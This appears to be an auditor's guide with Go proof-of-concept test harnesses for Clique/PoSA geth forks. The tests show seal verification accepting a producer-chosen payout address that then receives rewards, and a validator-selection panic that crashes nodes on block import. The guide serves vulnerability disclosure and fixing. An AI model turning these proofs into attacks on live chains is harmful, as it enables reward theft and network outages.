# Go PoC harness for Clique / PoSA forks

Goal: prove a consensus invariant break inside the target package, using its own unexported
helpers, with one positive case and one negative control. No node, no network, no mocks package.

## 0. Measure the package first

```bash
cd <repo> && export PATH=/usr/local/go/bin:$PATH GOTOOLCHAIN=local GOFLAGS=-mod=mod
go build ./consensus/clique/            # must print nothing
grep -n "^func New(" core/state/statedb.go    # arity differs per geth era (2 or 3 args)
grep -n "func newSnapshot\|func calcDifficulty\|func SealHash\|extraVanity\s*=\|extraSeal\s*=" \
  consensus/clique/*.go
```

## 1. Skeleton (adapt identifiers to the fork)

```go
package clique // in-package: needs the unexported verify/snapshot helpers

import (
	"crypto/ecdsa"
	"math/big"
	"testing"

	"github.com/ethereum/go-ethereum/common"
	"github.com/ethereum/go-ethereum/consensus"
	"github.com/ethereum/go-ethereum/core"
	"github.com/ethereum/go-ethereum/core/rawdb"
	"github.com/ethereum/go-ethereum/core/state"
	"github.com/ethereum/go-ethereum/core/types"
	"github.com/ethereum/go-ethereum/crypto"
	"github.com/ethereum/go-ethereum/params"
	lru "github.com/hashicorp/golang-lru"
)

// Build a config where the fork's value path is ACTIVE (all pre-fork blocks 0, fork at 1).
func pocConfig() *params.ChainConfig {
	z, one := big.NewInt(0), big.NewInt(1)
	return &params.ChainConfig{
		ChainID: big.NewInt(96), HomesteadBlock: z,
		EIP150Block: z, EIP155Block: z, EIP158Block: z,
		ByzantiumBlock: z, ConstantinopleBlock: z, PetersburgBlock: z, IstanbulBlock: z,
		BerlinBlock: z, LondonBlock: z,
		ErawanBlock: z,          // fork-gated behaviour that changes signing
		ChaophrayaBlock: one,    // turns on the reward/slash path
		BaselBlock: &params.BaselConfig{Block: one, Period: 3},
		Clique:     &params.CliqueConfig{Period: 5, Epoch: 300, Span: 50},
	}
}

func pocSign(h *types.Header, key *ecdsa.PrivateKey) {
	sig, err := crypto.Sign(SealHash(h).Bytes(), key) // fork may use a different seal hash
	if err != nil { panic(err) }
	copy(h.Extra[len(h.Extra)-extraSeal:], sig)
}

func pocEngine(cfg *params.ChainConfig) *Clique {
	sigs, _ := lru.NewARC(1)
	recents, _ := lru.NewARC(1)
	return &Clique{config: cfg, signatures: sigs, recents: recents}
}

// POC-1: a legitimately signed header is accepted while the payout field points elsewhere.
func TestPOC_PayoutFieldNotBoundToSigner(t *testing.T) {
	cfg := pocConfig()
	c := pocEngine(cfg)

	keyVal, _ := crypto.GenerateKey()
	addrVal := crypto.PubkeyToAddress(keyVal.PublicKey)
	keyForeign, _ := crypto.GenerateKey()
	addrForeign := crypto.PubkeyToAddress(keyForeign.PublicKey)

	snap := newSnapshot(cfg, c.signatures, 1, common.Hash{}, []common.Address{addrVal})
	snap.Validators = []common.Address{addrVal} // REQUIRED: post-fork inturn() indexes Validators

	h := &types.Header{
		Number: big.NewInt(1_000_000), GasLimit: 30_000_000, Time: 1_700_000_000,
		Extra:    make([]byte, extraVanity+extraSeal),
		Coinbase: addrForeign, // producer-controlled payout field
	}
	h.Difficulty = calcDifficulty(snap, addrVal) // in-turn difficulty
	pocSign(h, keyVal)

	if err := c.verifySealPoS(snap, h, nil); err != nil {
		t.Fatalf("POC FAILED: legit sealer with foreign payout rejected: %v", err)
	}
	t.Logf("POC CONFIRMED: sealer=%s accepted with payout=%s", addrVal.Hex(), addrForeign.Hex())

	// Negative control of the same class: an unknown key must be rejected.
	bad := *h
	bad.Extra = make([]byte, extraVanity+extraSeal)
	pocSign(&bad, keyForeign)
	if err := c.verifySealPoS(snap, &bad, nil); err == nil {
		t.Fatalf("CONTROL FAILED: unknown signer accepted")
	}
	t.Logf("CONTROL OK: unknown signer rejected")
}

// Stub the contract client WITHOUT importing the gomock package (import cycle):
// embed the interface, override only the method the path calls.
type pocStubClient struct {
	ContractClient
	called bool
	val    common.Address
	amount *big.Int
}

func (p *pocStubClient) DistributeToValidator(contract common.Address, amount *big.Int,
	validator common.Address, statedb *state.StateDB, header *types.Header, chain core.ChainContext,
	txs *[]*types.Transaction, receipts *[]*types.Receipt, receivedTxs *[]*types.Transaction,
	usedGas *uint64, mining bool) error {
	p.called, p.val, p.amount = true, validator, amount
	return nil
}

// POC-2: the state transition pays the producer-controlled address.
func TestPOC_SystemBalancePaidToArbitraryAddress(t *testing.T) {
	cfg := pocConfig()
	c := pocEngine(cfg)
	stub := &pocStubClient{}
	c.contractClient = stub

	keyVal, _ := crypto.GenerateKey()
	addrVal := crypto.PubkeyToAddress(keyVal.PublicKey)
	keyForeign, _ := crypto.GenerateKey()
	addrForeign := crypto.PubkeyToAddress(keyForeign.PublicKey)

	snap := newSnapshot(cfg, c.signatures, 1, common.Hash{}, []common.Address{addrVal})
	snap.Validators = []common.Address{addrVal}
	snap.SystemContracts.StakeManager = common.HexToAddress("0x00000000000000000000000000000000000000AA")

	h := &types.Header{Number: big.NewInt(1_000_000), GasLimit: 30_000_000, Coinbase: addrForeign}
	h.Difficulty = calcDifficulty(snap, addrVal)

	db := rawdb.NewMemoryDatabase()
	st, err := state.New(common.Hash{}, state.NewDatabase(db), nil) // 3-arg: geth >=1.10; drop snaps on older
	if err != nil { t.Fatalf("state: %v", err) }
	reward := big.NewInt(5_000_000_000_000_000_000) // 5 tokens
	st.SetBalance(consensus.SystemAddress, reward)

	var txs, sysTxs []*types.Transaction
	var receipts []*types.Receipt
	var used uint64
	if err := c.distributeIncoming(h.Coinbase, st, h, nil, &txs, &receipts, &sysTxs, &used, false, snap); err != nil {
		t.Fatalf("POC FAILED: %v", err)
	}
	if got := st.GetBalance(addrForeign); got.Cmp(reward) != 0 {
		t.Fatalf("POC FAILED: foreign=%s want %s", got, reward)
	}
	if !stub.called || stub.val != addrForeign {
		t.Fatalf("POC FAILED: contract not called for foreign address")
	}
	t.Logf("POC CONFIRMED: %s moved to %s and DistributeToValidator called for it", reward, addrForeign.Hex())

	if got := st.GetBalance(addrVal); got.Sign() != 0 { // control: real validator untouched
		t.Fatalf("CONTROL FAILED: validator balance changed: %s", got)
	}
	t.Logf("CONTROL OK: real validator balance untouched")
}
```

## 2. Run it three times, honestly

```bash
for i in 1 2 3; do
  echo "--- putaran $i $(date -u +%FT%TZ)"
  go test -count=1 -run 'TestPOC_' -v ./consensus/clique/ | grep -E 'POC CONFIRMED|CONTROL|PASS|FAIL'
done | tee findings/POC-3x-$(date -u +%Y%m%d).txt
```

`-count=1` is mandatory: without it the second and third runs print `(cached)` and prove
nothing. Fresh keys per run also make the addresses differ, so the log visibly is not a replay.

## 3. Pitfalls that cost a full cycle each

| Symptom | Cause | Fix |
|---|---|---|
| `undefined: <Type>` from `go vet file_test.go` | vet compiles the single file, not the package | run `go test ./pkg/`; ignore the vet line |
| `panic: integer divide by zero` at `Snapshot.inturn` | post-fork branch indexes `s.Validators`, which is empty | `snap.Validators = []common.Address{...}` |
| import cycle when using the gomock package | mock package imports the package under test | embed the interface in a stub struct, override one method |
| test always passes, even for the wrong reason | assertion written against a hand-set value, not the path | assert on state written by the code under test (balances, counters), plus a negative control |
| wrong path audited | `FinalizeAndAssemble` (mining) uses the local key; only `Finalize` (import) is consensus | quote and test the import path |

## 4. What the report needs from this harness

- the file:line where the field is written honestly (`Prepare`)
- the file:line where it is used unverified (verification function, and the payout call)
- the pasted output of both tests, including the CONTROL lines
- one sentence naming the invariant ("the payout address must equal the recovered seal signer")
- the fix as an assertion in the verifier plus a regression test, not a sanitizer

## 5. Proving a panic path (crash / DoS class)

A discarded error or an empty set can turn a *rejected block* into a **process panic** on every
node that imports the block. That is a different finding class from a value-transfer bug and it
needs a different assertion: the evidence is that the process dies, so capture the panic instead
of a return value.

```go
// Stub the contract client so the failure input is deterministic.
type pocEmptyEligible struct{ ContractClient }

func (p *pocEmptyEligible) GetEligibleValidators(h common.Hash, n uint64) ([]*ctypes.Validator, error) {
	return nil, nil // contract returns nothing; the caller discards the error
}

func TestPOC_SelectionPanic(t *testing.T) {
	c := pocEngine(pocConfig())
	c.contractClient = &pocEmptyEligible{}
	parent := &types.Header{Number: new(big.Int).SetUint64(c.config.Clique.Span), GasLimit: 30_000_000}

	for name, seed := range map[string]*types.Header{"nil-seed": nil, "empty-set": parent} {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Logf("POC CONFIRMED (%s): %v", name, r) // quote this line in the report
					return
				}
				t.Errorf("POC FAILED (%s): returned instead of panicking", name)
			}()
			_, _ = c.selectNextValidatorSet(parent, seed)
		}()
	}
}
```

Rules for this class:

- Assert the panic with `recover()`; a test that only checks "no error" misses it entirely.
- Log the panic value verbatim (`index out of range [-1]`), not a paraphrase — triage reads the
  runtime text, and the file:line of the discarded error sits beside it.
- Prove it on the import path (`Finalize` → helper), not a helper reachable only from sealing: a
  miner-side crash is a local nuisance, an import-side crash halts every node.
- Say who can reach it. If only the validator contract's own state produces the empty set, report
  Low/Medium availability, not Critical DoS — say "crash-on-import", not "remote takeover".
- Two inputs landing on the same `slice[-1]` are one finding, not two: describe both triggers in
  one report with a single fix.
